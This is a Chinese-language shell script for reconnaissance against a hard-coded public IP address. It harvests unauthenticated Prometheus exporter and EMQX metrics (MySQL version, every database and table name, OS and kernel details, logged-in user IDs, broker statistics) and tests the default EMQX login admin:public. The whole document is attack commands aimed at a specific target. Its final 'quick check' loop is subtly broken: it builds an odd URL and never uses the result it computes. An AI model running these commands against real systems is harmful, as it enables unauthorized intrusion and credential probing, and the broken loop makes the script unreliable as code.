# Prometheus exporter / EMQX 免认证指标泄露 —— 侦察与判据

T=103.109.101.17          # 换成目标
OUT=./exporter_recon
mkdir -p $OUT

## 1) mysqld_exporter 9104 —— 被监控 DB 的版本 / 端口 / 连接统计 / 全部库表结构
curl -m10 -s -D $OUT/9104.hdr "http://$T:9104/metrics" -o $OUT/9104.metrics
head -5 $OUT/9104.hdr
grep -E '^mysql_up |^mysql_version_info|^mysql_global_variables_(port|max_connections)|^mysql_global_status_(aborted_connects|max_used_connections)' $OUT/9104.metrics
# 库名与「库.表」结构（information_schema 采集器）
grep -oE 'schema="[^"]+"' $OUT/9104.metrics | sort -u
grep -oE 'schema="[^"]+",table="[^"]+"' $OUT/9104.metrics | sort -u | head -50

## 2) node_exporter 9100 —— OS / 内核 / 磁盘 / 交互用户
curl -m10 -s "http://$T:9100/metrics" -o $OUT/9100.metrics
grep -E '^node_exporter_build_info|^node_os_info|^node_uname_info' $OUT/9100.metrics
grep -E '^node_filesystem_(size|avail)_bytes' $OUT/9100.metrics | head
grep -oE 'mountpoint="/run/user/[0-9]+"' $OUT/9100.metrics | sort -u   # 交互登录用户 uid

## 3) EMQX 5 控制台 18083 —— broker 统计与节点名（指标面免认证）
curl -m10 -s -D $OUT/18083_stats.hdr "http://$T:18083/api/v5/prometheus/stats" -o $OUT/18083_stats.txt
head -5 $OUT/18083_stats.hdr
grep -E '^emqx_(connections|sessions|subscriptions|messages)_count' $OUT/18083_stats.txt
curl -m10 -s "http://$T:18083/status"; echo
# 登录面鉴权是否正常（示例：默认口令全部应 401/403，属正常，不是漏洞）
curl -m6 -s -o /dev/null -w '%{http_code}\n' -u admin:public "http://$T:18083/api/v5/status"

## 4) 一条命令快速判别（任一命中即计入）
for p in "9104/metrics:mysql_version_info" "9100/metrics:node_os_info" "18083/api/v5/prometheus/stats:emqx_connections_count"; do
  port=${p%%/*}; key=${p##*:}
  code=$(curl -m8 -s -o /dev/null -w '%{http_code}' "http://$T:$port/../${p#*/}" 2>/dev/null)
  echo "$p -> see $OUT"
done
